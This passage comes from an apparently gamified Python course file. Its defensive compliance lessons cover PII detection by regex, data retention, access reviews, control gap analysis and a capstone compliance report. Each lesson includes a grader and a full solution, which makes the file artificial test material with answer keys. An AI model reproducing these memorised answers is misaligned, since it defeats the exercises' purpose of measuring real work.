    references: [
      { title: "AWS Macie — Sensitive data discovery", url: "https://docs.aws.amazon.com/macie/latest/user/what-is-macie.html" },
      { title: "GDPR — What is personal data?", url: "https://commission.europa.eu/law/law-topic/data-protection/reform/what-personal-data_en" },
      { title: "GDPR — official text & summaries", url: "https://gdpr.eu/" },
      { title: "PCI Security Standards Council", url: "https://www.pcisecuritystandards.org/" },
    ],
    story: `📋 Compliance automation. GDPR/PCI start with knowing where personal data lives. Scan records for emails and SSNs.`,
    concept: `Use regex alternation to match either pattern:
<pre>import re
re.search(r"\\w+@\\w+\\.\\w+|\\d{3}-\\d{2}-\\d{4}", text)</pre>`,
    task: `Build <code>pii_records</code> — records containing an email OR an SSN (expect 2 records).`,
    starter: `import re\nrecords = [\n    "user John, email john@acme.com",\n    "note: call vendor tomorrow",\n    "ssn 123-45-6789 on file",\n    "ticket closed",\n]\n\n# pii_records = records containing email or SSN\n`,
    check: `
if 'pii_records' not in globals():
    _feedback = "Create pii_records."
elif len(pii_records) == 2 and "user John, email john@acme.com" in pii_records and "ssn 123-45-6789 on file" in pii_records:
    _passed = True; _feedback = "PII located — the first step of any data-protection program. 📋"
else:
    _feedback = f"Expected the email and SSN records (2), got {pii_records}."
`,
    hints: ["Keep records where re.search(pattern, r) matches.", "Pattern: email OR ssn with | alternation.", 'Keep each record that matches the PII pattern (an email or an SSN, joined with alternation).'],
    solution: `import re\nrecords = [\n    "user John, email john@acme.com",\n    "note: call vendor tomorrow",\n    "ssn 123-45-6789 on file",\n    "ticket closed",\n]\n\npii_records = [r for r in records if re.search(r"\\w+@\\w+\\.\\w+|\\d{3}-\\d{2}-\\d{4}", r)]\nprint(pii_records)`,
  },
  {
    id: "l98", world: "w20", title: "Retention Policy", xp: 120,
    deepDive: `Keeping data longer than needed is both a compliance violation (GDPR storage limitation) and extra breach risk. Enforce retention by flagging what's past its window:
<pre>expired = sorted(r["id"] for r in records if r["age_days"] > 365)</pre>
<p>"Collect minimally, keep briefly, delete securely" — data you don't hold can't be stolen or subpoenaed.</p>`,
    examples: [
      `<b>Purge candidates:</b> records older than the retention window (e.g., 365 days).`,
      `<b>Automate:</b> lifecycle rules (S3 lifecycle, DB TTLs) delete/expire data on schedule.`,
    ],
    pitfalls: [
      `Legal holds / regulatory minimums can <i>require</i> keeping some data — retention is both a max and sometimes a min.`,
      `"Delete" must be real (including backups and replicas), not just hiding the row.`,
      `Different data classes have different windows — one global rule is usually wrong.`,
    ],
    why: `Data minimization and retention are explicit GDPR principles and common audit findings. Knowing retention is a max (and sometimes a legally-required min) shows real governance understanding.`,
    keyPoints: [
      "Flag and purge data past its retention window.",
      "Minimize collection; delete securely (incl. backups).",
      "Respect legal holds / regulatory minimums; per-class windows.",
    ],
    references: [
      { title: "GDPR — Principles (storage limitation)", url: "https://gdpr-info.eu/art-5-gdpr/" },
      { title: "AWS — S3 Lifecycle / expiration", url: "https://docs.aws.amazon.com/AmazonS3/latest/userguide/object-lifecycle-mgmt.html" },
      { title: "GDPR — official text & summaries", url: "https://gdpr.eu/" },
      { title: "PCI Security Standards Council", url: "https://www.pcisecuritystandards.org/" },
    ],
    story: `Keeping data longer than policy is a compliance violation (and extra breach risk). Find records to purge.`,
    concept: `A retention policy caps age. Anything older must go.`,
    task: `Build <code>expired</code> — ids of records older than 365 days (expect <code>[1, 3]</code>).`,
    starter: `records = [\n    {"id": 1, "age_days": 400},\n    {"id": 2, "age_days": 100},\n    {"id": 3, "age_days": 800},\n    {"id": 4, "age_days": 30},\n]\n\n# expired = ids older than 365 days (sorted)\n`,
    check: `
if 'expired' not in globals():
    _feedback = "Create expired."
elif sorted(expired) == [1, 3]:
    _passed = True; _feedback = "Over-retained data flagged for purge — retention enforced. 🗑️"
else:
    _feedback = f"Expected [1,3], got {expired}."
`,
    hints: ["Filter r['age_days'] > 365.", "Collect the ids of records older than the retention window, sorted."],
    solution: `records = [\n    {"id": 1, "age_days": 400},\n    {"id": 2, "age_days": 100},\n    {"id": 3, "age_days": 800},\n    {"id": 4, "age_days": 30},\n]\n\nexpired = sorted(r["id"] for r in records if r["age_days"] > 365)\nprint(expired)`,
  },
  {
    id: "l99", world: "w20", title: "Access Review", xp: 140,
    deepDive: `Permissions drift as people change roles ("privilege creep"). Periodic <b>access reviews</b> (access certification) catch entitlements beyond what a role should have — set subtraction finds the excess:
<pre>over = sorted(u["name"] for u in users
              if set(u["scopes"]) - ROLE_SCOPES[u["role"]])</pre>
<p>SOC 2 / ISO 27001 / PCI all require recurring access recertification — and it directly enforces least privilege.</p>`,
    examples: [
      `<b>Flag excess:</b> a user whose granted scopes exceed their role's allowed set.`,
      `<b>Joiner-Mover-Leaver:</b> reviews catch "mover" leftovers — access accumulated from a previous role.`,
    ],
    pitfalls: [
      `Reviews that rubber-stamp ("looks fine") add no value — require justification for retained access.`,
      `Only reviewing humans misses service accounts/tokens, which often hold the broadest access.`,
      `Point-in-time reviews miss drift between cycles — pair with continuous analyzers.`,
    ],
    why: `Access recertification is a named control in every major framework and a real audit deliverable. Tying it to least privilege and Joiner-Mover-Leaver is the governance-savvy answer.`,
    keyPoints: [
      "Access review finds entitlements beyond the role (excess).",
      "Required by SOC 2/ISO/PCI; enforces least privilege.",
      "Include service accounts; justify retained access.",
    ],
    references: [
      { title: "NIST — Access control (AC) family", url: "https://csrc.nist.gov/projects/risk-management/sp800-53-controls/release-search#!/families" },
      { title: "Microsoft Entra — Access reviews", url: "https://learn.microsoft.com/en-us/entra/id-governance/access-reviews-overview" },
      { title: "GDPR — official text & summaries", url: "https://gdpr.eu/" },
      { title: "PCI Security Standards Council", url: "https://www.pcisecuritystandards.org/" },
    ],
    story: `Periodic access reviews catch permission creep. Find users holding scopes beyond their role.`,
    concept: `Set subtraction finds the excess:
<pre>set(user_scopes) - ROLE_SCOPES[role]   # non-empty = too much access</pre>`,
    task: `Build <code>over_privileged</code> — names of users whose <code>scopes</code> exceed what their <code>role</code> allows (expect <code>['ben']</code>).`,
    starter: `ROLE_SCOPES = {"analyst": {"read"}, "admin": {"read", "write", "delete"}}\nusers = [\n    {"name": "amy", "role": "analyst", "scopes": ["read"]},\n    {"name": "ben", "role": "analyst", "scopes": ["read", "delete"]},\n    {"name": "cara", "role": "admin", "scopes": ["read", "write"]},\n]\n\n# over_privileged = users whose scopes exceed their role (sorted)\n`,
    check: `
if 'over_privileged' not in globals():
    _feedback = "Create over_privileged."
elif sorted(over_privileged) == ["ben"]:
    _passed = True; _feedback = "Permission creep caught — this is the access-review control in code. 🔍"
else:
    _feedback = f"Expected ['ben'], got {over_privileged}."
`,
    hints: ["Excess = set(u['scopes']) - ROLE_SCOPES[u['role']].", "Keep users where that set is non-empty.", "A user is over-privileged when their scopes minus the role's allowed scopes is non-empty — keep and sort those names."],
    solution: `ROLE_SCOPES = {"analyst": {"read"}, "admin": {"read", "write", "delete"}}\nusers = [\n    {"name": "amy", "role": "analyst", "scopes": ["read"]},\n    {"name": "ben", "role": "analyst", "scopes": ["read", "delete"]},\n    {"name": "cara", "role": "admin", "scopes": ["read", "write"]},\n]\n\nover_privileged = sorted(u["name"] for u in users if set(u["scopes"]) - ROLE_SCOPES[u["role"]])\nprint(over_privileged)`,
  },
  {
    id: "l100", world: "w20", title: "Control Gap Analysis", xp: 120,
    deepDive: `An audit compares <b>required</b> controls to what's <b>implemented</b> and reports the gaps — set difference:
<pre>missing = sorted(REQUIRED - implemented)</pre>
<p>This is the heart of a readiness assessment against a framework (SOC 2 TSC, ISO 27001 Annex A, CIS): map each required control to evidence, flag the ones with none.</p>`,
    examples: [
      `<b>Gap list:</b> required controls not yet implemented become the remediation backlog.`,
      `<b>Evidence mapping:</b> each control links to a policy, config, or log that proves it's in place.`,
    ],
    pitfalls: [
      `"Implemented" without <b>evidence</b> won't pass an audit — controls must be demonstrable.`,
      `A control existing on paper but not operating effectively is still a gap (design vs operating effectiveness).`,
      `Frameworks overlap — map once to a common control set to avoid duplicate work.`,
    ],
    why: `Gap analysis is the core of SOC 2 / ISO readiness and a frequent GRC task. Knowing "evidence, and design vs operating effectiveness" is what separates real audit prep from a checklist.`,
    keyPoints: [
      "Gap = required controls minus implemented (with evidence).",
      "Controls need demonstrable evidence, operating effectively.",
      "Map once to a common control set across frameworks.",
    ],
    references: [
      { title: "AICPA — SOC 2 / Trust Services Criteria", url: "https://www.aicpa-cima.com/resources/landing/system-and-organization-controls-soc-suite-of-services" },
      { title: "ISO/IEC 27001", url: "https://www.iso.org/standard/27001" },
      { title: "GDPR — official text & summaries", url: "https://gdpr.eu/" },
      { title: "PCI Security Standards Council", url: "https://www.pcisecuritystandards.org/" },
    ],
    story: `An audit compares required controls to what's implemented. Report the gaps.`,
    concept: `Set difference again — required minus implemented:
<pre>sorted(REQUIRED - implemented)</pre>`,
    task: `Build <code>missing</code> — required controls not yet implemented (expect <code>['access_review', 'mfa']</code>).`,
    starter: `REQUIRED = {"encryption", "mfa", "logging", "backups", "access_review"}\nimplemented = {"encryption", "logging", "backups"}\n\n# missing = required controls not implemented (sorted)\n`,
    check: `
if 'missing' not in globals():
    _feedback = "Create missing."
elif sorted(missing) == ["access_review", "mfa"]:
    _passed = True; _feedback = "Gap analysis done — the heart of a SOC 2 / ISO audit. 📑"
else:
    _feedback = f"Expected ['access_review','mfa'], got {missing}."
`,
    hints: ["Use set difference REQUIRED - implemented.", "The missing controls are the required set minus what is implemented — sort the difference."],
    solution: `REQUIRED = {"encryption", "mfa", "logging", "backups", "access_review"}\nimplemented = {"encryption", "logging", "backups"}\n\nmissing = sorted(REQUIRED - implemented)\nprint(missing)`,
  },
  {
    id: "l101", world: "w20", title: "BOSS: Compliance Report", xp: 300,
    deepDive: `The final Python capstone unifies governance checks into one automated report with an overall verdict:
<pre>def compliance_scan(records, users, role_scopes, required, implemented):
    expired = [...over-retained...]
    over    = [...over-privileged...]
    missing = sorted(required - implemented)
    return {"expired": expired, "over_privileged": over,
            "missing_controls": missing,
            "compliant": not (expired or over or missing)}</pre>
<p>"Compliant" is True only when every check is clean — continuous, automated compliance (compliance-as-code) instead of a once-a-year scramble.</p>`,
    examples: [
      `<b>One verdict:</b> retention + access + control gaps → a single pass/fail plus the detail to fix.`,
      `<b>Continuous:</b> run it in CI / on a schedule so drift is caught immediately, not at audit time.`,
    ],
    pitfalls: [
      `A boolean verdict hides nuance — always include the detail so teams know <i>what</i> to fix.`,
      `Automated checks cover technical controls; many framework controls are process/people (training, policies) — don't claim 100% from code alone.`,
      `Compliant ≠ secure — frameworks are a floor, not a ceiling.`,
    ],
    why: `Compliance-as-code (continuous, automated evidence) is where GRC is heading and a strong thing to demonstrate. The nuance "compliant isn't secure; code can't cover people-controls" is the senior take.`,
    keyPoints: [
      "Unify governance checks into one automated, continuous report.",
      "Give a verdict AND the detail to remediate.",
      "Compliance is a floor, not security; code can't cover people-controls.",
    ],
    references: [
      { title: "AWS — Compliance as code (Config conformance packs)", url: "https://docs.aws.amazon.com/config/latest/developerguide/conformance-packs.html" },
      { title: "NIST — OSCAL (compliance as code)", url: "https://pages.nist.gov/OSCAL/" },
      { title: "GDPR — official text & summaries", url: "https://gdpr.eu/" },
      { title: "PCI Security Standards Council", url: "https://www.pcisecuritystandards.org/" },
    ],
    story: `🏆 The final world's boss. Produce an automated compliance report: over-retained records, over-privileged users, and missing controls — with an overall pass/fail.`,
    concept: `Combine the three checks and compute compliance:
<pre>def compliance_scan(records, users, role_scopes, required, implemented):
    expired = sorted(r["id"] for r in records if r["age_days"] > 365)
    over = sorted(u["name"] for u in users if set(u["scopes"]) - role_scopes[u["role"]])
    missing = sorted(required - implemented)
    return {"expired": expired, "over_privileged": over,
            "missing_controls": missing,
            "compliant": not (expired or over or missing)}</pre>`,
    task: `Write <code>compliance_scan(records, users, role_scopes, required, implemented)</code> and call it into <code>report</code>.`,
    starter: `records = [{"id": 1, "age_days": 400}, {"id": 2, "age_days": 100}, {"id": 3, "age_days": 800}, {"id": 4, "age_days": 30}]\nusers = [\n    {"name": "amy", "role": "analyst", "scopes": ["read"]},\n    {"name": "ben", "role": "analyst", "scopes": ["read", "delete"]},\n    {"name": "cara", "role": "admin", "scopes": ["read", "write"]},\n]\nROLE_SCOPES = {"analyst": {"read"}, "admin": {"read", "write", "delete"}}\nREQUIRED = {"encryption", "mfa", "logging", "backups", "access_review"}\nIMPLEMENTED = {"encryption", "logging", "backups"}\n\n# define compliance_scan(...); then report = compliance_scan(records, users, ROLE_SCOPES, REQUIRED, IMPLEMENTED)\n`,
    check: `
if 'compliance_scan' not in globals() or not callable(compliance_scan):
    _feedback = "Define compliance_scan(records, users, role_scopes, required, implemented)."
else:
    _r = globals().get("report")
    if (isinstance(_r, dict)
            and sorted(_r.get("expired", [])) == [1, 3]
            and sorted(_r.get("over_privileged", [])) == ["ben"]
            and sorted(_r.get("missing_controls", [])) == ["access_review", "mfa"]
            and _r.get("compliant") is False):
        _passed = True; _feedback = "🏆 FINAL BOSS DEFEATED. An automated compliance report — retention, access review, and control gaps with a verdict. You've completed every world. 🎓"
    else:
        _feedback = f"Report needs expired [1,3], over_privileged ['ben'], missing ['access_review','mfa'], compliant False. Got {_r}."
`,
    hints: [
      "Reuse your retention, access-review, and gap-analysis one-liners.",
      "compliant = not (expired or over or missing).",
      "Return all four in a dict and call it into report.",
    ],
    solution: `records = [{"id": 1, "age_days": 400}, {"id": 2, "age_days": 100}, {"id": 3, "age_days": 800}, {"id": 4, "age_days": 30}]\nusers = [\n    {"name": "amy", "role": "analyst", "scopes": ["read"]},\n    {"name": "ben", "role": "analyst", "scopes": ["read", "delete"]},\n    {"name": "cara", "role": "admin", "scopes": ["read", "write"]},\n]\nROLE_SCOPES = {"analyst": {"read"}, "admin": {"read", "write", "delete"}}\nREQUIRED = {"encryption", "mfa", "logging", "backups", "access_review"}\nIMPLEMENTED = {"encryption", "logging", "backups"}\n\ndef compliance_scan(records, users, role_scopes, required, implemented):\n    expired = sorted(r["id"] for r in records if r["age_days"] > 365)\n    over = sorted(u["name"] for u in users if set(u["scopes"]) - role_scopes[u["role"]])\n    missing = sorted(required - implemented)\n    return {"expired": expired, "over_privileged": over, "missing_controls": missing, "compliant": not (expired or over or missing)}\n\nreport = compliance_scan(records, users, ROLE_SCOPES, REQUIRED, IMPLEMENTED)\nprint(report)`,
  },
];
